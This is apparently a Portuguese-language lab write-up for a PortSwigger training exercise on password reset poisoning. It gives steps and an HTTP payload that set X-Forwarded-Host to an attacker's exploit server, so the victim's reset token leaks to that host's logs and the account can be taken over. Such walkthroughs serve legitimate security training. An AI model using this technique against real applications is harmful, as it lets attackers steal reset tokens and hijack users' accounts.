# Lab 11 — Password Reset Poisoning via Middleware

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/authentication/other-mechanisms/lab-password-reset-poisoning-via-middleware
**Categoria:** Authentication

## Objetivo
Envenenar o link de reset de senha de Carlos para que o token seja enviado ao servidor controlado pelo atacante, e então usar esse token para redefinir a senha de Carlos.

## Vulnerabilidade
O header `X-Forwarded-Host` é usado pelo servidor (ou pelo middleware/proxy reverso à sua frente) para construir o link de reset de senha enviado por email, sem validar se o domínio especificado pertence à aplicação. Isso permite que um atacante redirecione o token de reset para qualquer servidor.

## Credenciais
- Conta própria: `wiener:peter`
- Vítima: `carlos`

## Passos para resolver
1. Testar a funcionalidade de reset com próprio usuário (`wiener`) para entender o fluxo
2. Enviar `POST /forgot-password` ao Repeater
3. Adicionar o header malicioso e alterar o username para carlos:
   ```http
   X-Forwarded-Host: SEU-EXPLOIT-SERVER.exploit-server.net
   ```
   E no body: `username=carlos`
4. Enviar a requisição — Carlos recebe um email com link de reset apontando para o exploit server
5. Acessar o log do exploit server e capturar o token no `GET /forgot-password?temp-forgot-password-token=TOKEN`
6. Usar um link legítimo de reset da própria conta (de quando testou no passo 1), substituir o token pelo roubado
7. Definir nova senha para Carlos e fazer login

## Payload / Exploit
```http
POST /forgot-password HTTP/1.1
X-Forwarded-Host: evil-attacker.exploit-server.net

username=carlos
```

```
# Token capturado no access log do exploit server:
GET /forgot-password?temp-forgot-password-token=TOKEN_ROUBADO

# Usar o token legítimo de reset da sua conta,
# substituindo apenas o valor do token pelo roubado
```

## Por que funciona
Proxies reversos e balanceadores de carga usam `X-Forwarded-Host` para informar ao servidor de aplicação o host original da requisição. Aplicações que confiam nesse header para construir URLs absolutas nos emails (como links de reset) ficam vulneráveis: o atacante injeta seu próprio domínio, e o email enviado à vítima contém um link para o servidor do atacante. Quando a vítima clica no link (ou o sistema de email scanner acessa automaticamente), o token aparece no access log do servidor malicioso.
